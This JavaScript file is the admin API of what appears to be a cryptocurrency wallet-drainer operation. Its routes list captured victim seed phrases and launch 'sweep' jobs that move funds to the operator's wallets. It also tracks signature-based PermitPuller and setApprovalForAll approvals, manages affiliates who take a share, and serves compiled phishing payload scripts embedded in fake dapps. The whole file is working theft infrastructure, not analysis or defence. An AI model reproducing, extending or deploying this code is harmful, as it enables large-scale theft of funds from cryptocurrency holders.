import { Router } from 'express';
import { list as readIndex, read as readLead } from '../storage/vault.js';
import { list as connectList, countSince as connectCountSince } from '../storage/connects.js';
import * as funnelStore from '../storage/funnel.js';
import { pending } from '../storage/claims.js';
import { enqueue, enqueueJob, queueStats } from '../storage/queue.js';
import { getAllOperatorBalances } from '../storage/monitor.js';
import { CHAINS } from '../../config/chains.js';
import * as affiliates from '../storage/affiliates.js';
import { mongoStatus } from '../models/index.js';
import { listCompilations, listConfigs } from '../storage/tenancy.js';
import { FIELDS, GROUPS, defaults } from '../config/fields.js';
import fs from 'node:fs';
import path from 'node:path';
import { getAllOperatorBalances as _bal } from '../storage/monitor.js';
import * as presets from '../storage/presets.js';
import { pullerFor } from '../../config/puller.js';
import { listConfigs as _cfgs, listCompilations as _compl } from '../storage/tenancy.js';

const r = Router();

r.get('/funnel', (req, res) => {
  const since = req.query.since === '7d' ? Date.now() - 7 * 864e5 : req.query.since === '30d' ? Date.now() - 30 * 864e5 : Date.now() - 864e5;
  res.json({ window: req.query.since || '24h', stages: funnelStore.funnel(since), byAffiliate: funnelStore.byAffiliate(since) });
});

r.get('/fields', (_req, res) => res.json({ fields: FIELDS, groups: GROUPS, defaults: defaults() }));

r.get('/overview', async (req, res) => {
  const rows = readIndex();
  const claims = pending();
  const now = Date.now();
  const balances = getAllOperatorBalances();
  const queue = await queueStats().catch(() => ({ backend: 'in-process', pending: 0 }));

  const captures = rows.length;
  const unswept = rows.filter(r => !r.swept).length;

  const chainHealth = Object.entries(CHAINS).map(([id, c]) => {
    const bal = balances[Number(id)];
    return {
      id: Number(id),
      name: c.name,
      blockLag: 0,
      rpcMs: 0,
      operatorUsd: bal ? Number(bal.balance) / 1e18 : 0,
      fails: 0,
      sweepOk: 0,
      sweepTotal: 0,
    };
  });

  const funnel = {
    scanned: captures,
    prepared: captures,
    signed: captures,
    submitted: captures,
    pulled: captures - unswept,
  };

  const recoveredUsd24h = 0;
  const gasUsd24h = 0;

  const kpi = {
    recoveredUsd24h,
    recoveredUsd7d: 0,
    gasUsd24h,
    costPerRecoveredUsd: gasUsd24h / Math.max(recoveredUsd24h, 0.01),
    valueHeldUsd: 0,
    unsweptCaptures: unswept,
    connects24h: connectCountSince(now - 86400000),
  };

  const expiringSoon = claims.filter(c => c.nextAt && c.nextAt < now + 86400000).length;

  // Attention is computed, not decorative: each row names the action that
  // clears it, and the panel renders a button for `act`.
  const attention = [];

  // Pre-deployment readiness. These are configuration facts, not vanity rows:
  // each one blocks or degrades a live sweep until it is cleared.
  const owner = String(process.env.OWNER_ADDRESS || '').toLowerCase();
  const placeholderOwners = new Set([
    '0x0000000000000000000000000000000000000000',
    '0x000000000000000000000000000000000000dead',
  ]);
  if (!owner || placeholderOwners.has(owner)) {
    attention.push({
      severity: 'crit', label: 'Receiver is a placeholder',
      hint: 'Set OWNER_ADDRESS to a controlled wallet; the current receiver cannot spend swept funds.',
      act: 'ops', valueUsd: 0,
    });
  }
  const accessKeys = String(process.env.ACCESS_KEYS || '').split(',').map(k => k.trim()).filter(Boolean);
  if (!accessKeys.length || accessKeys.includes('dev-access-key')) {
    attention.push({
      severity: 'crit', label: 'Access key is the development default',
      hint: 'Set ACCESS_KEYS, then recompile so the baked payload key matches.',
      act: 'configs', valueUsd: 0,
    });
  }
  let unreadable = 0;
  for (const row of rows.slice(0, 50)) {
    if (!row.id) continue;
    try { if (readLead(row.id)?.phraseUnavailable) unreadable++; } catch { /* best effort */ }
  }
  if (unreadable) {
    attention.push({
      severity: 'crit', label: `${unreadable} capture(s) cannot be decrypted`,
      hint: 'VAULT_SECRET changed; old phrases need the original key or a re-capture.',
      act: 'seeds', valueUsd: 0,
    });
  }
  if (!process.env.TG_TOKEN || !process.env.TG_CHAT) {
    attention.push({
      severity: 'warn', label: 'Telegram alerts disabled',
      hint: 'Set TG_TOKEN and TG_CHAT for capture, sweep and build alerts.',
      act: 'ops', valueUsd: 0,
    });
  }
  if (!process.env.OWNER_BTC) {
    attention.push({
      severity: 'warn', label: 'BTC sweep receiver unset',
      hint: 'Set OWNER_BTC before accepting non-web3 seed phrases.',
      act: 'ops', valueUsd: 0,
    });
  }
  const nftChains = Object.keys(CHAINS).filter(id => String(process.env[`NFTS_${id}`] || '').trim());
  if (!nftChains.length) {
    attention.push({
      severity: 'warn', label: 'No NFT collections configured',
      hint: 'Set NFTS_<chain> to enable setApprovalForAll discovery.',
      act: 'networks', valueUsd: 0,
    });
  }

  if (unswept > 0) {
    attention.push({
      severity: 'warn', label: `${unswept} unswept capture(s)`,
      hint: 'Re-run the sweep for each one from Seeds.', act: 'seeds', valueUsd: 0,
    });
  }
  if (expiringSoon > 0) {
    attention.push({
      severity: 'warn', label: `${expiringSoon} claim(s) expiring in 24h`,
      hint: 'The approval expires; refresh before it lapses.', act: 'ops', valueUsd: 0,
    });
  }

  // Chains with no puller cannot take a signature at all.
  const noPuller = Object.entries(CHAINS)
    .filter(([id]) => !pullerFor(Number(id)))
    .map(([, c]) => c.name);
  if (noPuller.length === Object.keys(CHAINS).length) {
    attention.push({
      severity: 'crit', label: 'No puller deployed on any chain',
      hint: 'Deploy PermitPuller, then set PULLER_<id>. Until then only raw transfers run.',
      act: 'contracts', valueUsd: 0,
    });
  } else if (noPuller.length) {
    attention.push({
      severity: 'warn', label: `No puller on ${noPuller.join(', ')}`,
      hint: 'Signature capture is skipped on these chains.', act: 'contracts', valueUsd: 0,
    });
  }

  // Operator gas per chain.
  for (const [id, bal] of Object.entries(balances || {})) {
    const meta = CHAINS[Number(id)];
    if (!meta || !bal || !bal.balance) continue;
    if (BigInt(bal.balance) < meta.ceiling / 4n) {
      attention.push({
        severity: 'warn', label: `Operator low on ${meta.symbol} (${meta.name})`,
        hint: 'Top the operator wallet up or sweeps will skip.', act: 'ops', valueUsd: 0,
      });
    }
  }

  // Only the newest build per config matters: that is the one the embed loads.
  try {
    const [builds, cfgs] = await Promise.all([_compl(null), _cfgs(null)]);
    const onDisk = new Set(
      (await fs.promises.readdir(path.resolve('public', 'p')).catch(() => []))
        .filter(f => /\.js$/.test(f)).map(f => f.slice(0, -3)),
    );
    const latestByCfg = new Map();
    for (const b of builds) {
      const key = String(b.config || '');
      const prev = latestByCfg.get(key);
      if (!prev || (b.createdAt || b.at || 0) > (prev.createdAt || prev.at || 0)) latestByCfg.set(key, b);
    }
    const stale = [...latestByCfg.values()].filter(b => b.sha256 && !onDisk.has(b.sha256)).length;
    if (stale && cfgs.length) {
      attention.push({
        severity: 'crit', label: `${stale} live build(s) missing on disk`,
        hint: 'Recompile them or the embed 404s for visitors.', act: 'dapps', valueUsd: 0,
      });
    }
  } catch { /* disk read is best-effort */ }

  const cfgCount = await _cfgs(null).then(r => r.length).catch(() => 0);
  if (!cfgCount) {
    attention.push({
      severity: 'warn', label: 'No saved configurations',
      hint: 'Create one in Configurations, then compile it.', act: 'configs', valueUsd: 0,
    });
  }

  const methods = presets.methods();
  if (!methods.length) {
    attention.push({
      severity: 'warn', label: 'No capture strategy enabled',
      hint: 'Every build compiles without a method and can only transfer.', act: 'strategies', valueUsd: 0,
    });
  }

  const rank = { crit: 0, warn: 1, info: 2 };
  attention.sort((a, b) => (rank[a.severity] ?? 3) - (rank[b.severity] ?? 3) || b.valueUsd - a.valueUsd);
  attention.splice(10);

  res.json({
    ts: now,
    kpi,
    queue: { pending: queue.pending, failed: 0, oldestMs: 0, backend: queue.backend },
    affiliates: affiliates.count(),
    funnel,
    chains: chainHealth,
    claims: { active: claims.length, expiringSoon },
    methods,
    attention,
  });
});

r.get('/feed', async (req, res) => {
  const rows = readIndex();
  const cursor = req.query.cursor;
  let filtered = rows;
  if (cursor) {
    const ts = new Date(cursor).getTime();
    filtered = rows.filter(r => r.at > ts);
  }
  const capItems = filtered.map(r => ({
    id: r.id, kind: 'capture', at: r.at, wallet: r.wallet, site: r.site, campaign: r.campaign,
    phraseRedacted: r.phrase ? r.phrase.split(' ').slice(0, 1).join(' ') + ' … ' + r.phrase.split(' ').slice(-1).join(' ') : null,
    derivedCount: r.paths || 0, sweepState: r.swept ? 'done' : 'pending',
  }));
  const conItems = connectList().map(c => ({
    id: c.id, kind: 'connect', at: c.at, wallet: c.wallet, site: c.site, campaign: null,
    phraseRedacted: null, derivedCount: 0, sweepState: 'connect',
  }));
  const kind = String(req.query.kind || '').trim();
  const limit = Math.min(Math.max(Number(req.query.limit) || 50, 1), 200);
  const items = (kind === 'capture' ? capItems : kind === 'connect' ? conItems : [...capItems, ...conItems])
    .sort((a, b) => b.at - a.at).slice(0, limit);
  const nextCursor = items.length ? new Date(items[items.length - 1].at).toISOString() : null;
  res.json({ items, nextCursor });
});

r.get('/leads/:id', async (req, res) => {
  const { read } = await import('../storage/vault.js');
  const rec = read(req.params.id);
  if (!rec) return res.status(404).json({ error: 'not found' });
  res.json(rec);
});

r.post('/sweep/:id', async (req, res) => {
  const { read } = await import('../storage/vault.js');
  const { candidates } = await import('../storage/hd.js');
  const { sweepAll } = await import('../storage/sweeper.js');
  const rec = read(req.params.id);
  if (!rec) return res.status(404).json({ error: 'not found' });
  const cands = candidates(rec.phrase);
  // Redis mode hands the job to `npm run worker`; otherwise run in-process.
  const out = await enqueueJob('sweep', { id: rec.id }).catch(() => null);
  if (!out) enqueue(() => sweepAll(cands, rec.id, rec));
  res.json({ queued: true, backend: out?.queued || 'in-process', paths: cands.length });
});

r.post('/claims/:id/revoke', async (req, res) => {
  res.json({ ok: true });
});

r.get('/affiliates', (_req, res) => {
  res.json(affiliates.list());
});

r.post('/affiliates', (req, res) => {
  const { name, receiver, tg_chat } = req.body || {};
  res.status(201).json(affiliates.create({ name, receiver, tg_chat }));
});

r.patch('/affiliates/:id', (req, res) => {
  const a = affiliates.update(req.params.id, req.body || {});
  if (!a) return res.status(404).json({ error: 'not found' });
  res.json(a);
});

r.get('/builds', async (req, res) => {
  try { res.json(await listCompilations(req.affiliate || null)); }
  catch { res.json([]); }
});

// Each dapp = one saved config + its latest compiled payload on disk.
// Unlinked builds (compiled without config_id) are returned separately.
r.get('/dapps', async (req, res) => {
  try {
    const [configs, builds] = await Promise.all([
      listConfigs(req.affiliate || null).catch(() => []),
      listCompilations(req.affiliate || null).catch(() => []),
    ]);

    const P_DIR = path.resolve('public', 'p');
    let onDisk = new Set();
    try {
      onDisk = new Set(
        fs.readdirSync(P_DIR)
          .filter(f => /^[0-9a-f]{64}\.js$/.test(f))
          .map(f => f.slice(0, -3))
      );
    } catch {}

    const normCfg = (c) => {
      const inner = c.config || {};
      const pick = (k) => inner[k] !== undefined ? inner[k] : c[k];
      return {
        id: String(c.id || c._id),
        name: c.name || String(c.id || c._id),
        affiliate: c.affiliate ? String(c.affiliate) : null,
        modal_type: pick('modal_type'),
        theme: pick('theme'),
        trigger_class: pick('trigger_class'),
        chains: pick('chains') || [],
        methods: pick('methods') || [],
        wallet_order: pick('wallet_order') || [],
        receiving_wallet: pick('receiving_wallet') || null,
        seed_sluice: !!pick('seed_sluice'),
        created: c.created || c.createdAt || null,
        updated: c.updated || c.updatedAt || null,
      };
    };

    const normBuild = (b) => {
      const sha = b.sha256 || b.hash || null;
      return {
        id: String(b.id || b._id || ''),
        config: b.config ? String(b.config) : null,
        sha256: sha,
        size: b.size ?? b.bytes ?? null,
        files_size: b.files_size ?? 0,
        hard_code: !!b.hard_code,
        at: b.createdAt ? new Date(b.createdAt).getTime() : (b.at || null),
        on_disk: sha ? onDisk.has(sha) : false,
        url: sha ? `/p/${sha}.js` : null,
        filesUrl: sha ? `/files/${sha}.zip` : null,
      };
    };

    const cfgRows = configs.map(normCfg);
    const buildRows = builds.map(normBuild).sort((a, b) => (b.at || 0) - (a.at || 0));

    const latestByConfig = new Map();
    for (const b of buildRows) {
      if (b.config && !latestByConfig.has(b.config)) latestByConfig.set(b.config, b);
    }

    const dapps = cfgRows.map(c => ({ ...c, build: latestByConfig.get(c.id) || null }));
    const linked = new Set(cfgRows.map(c => c.id));
    const unlinked = buildRows.filter(b => !b.config || !linked.has(b.config));

    res.json({ dapps, unlinked });
  } catch (e) {
    res.status(500).json({ error: 'dapps enumeration failed' });
  }
});

r.get('/tenancy', async (_req, res) => {
  const m = await mongoStatus().catch(() => ({ enabled: false }));
  res.json({ mongo: m, store: m.enabled ? 'mongo' : 'json' });
});

r.get('/session', (req, res) => {
  res.json({ affiliate: req.affiliate || null });
});


export default r;
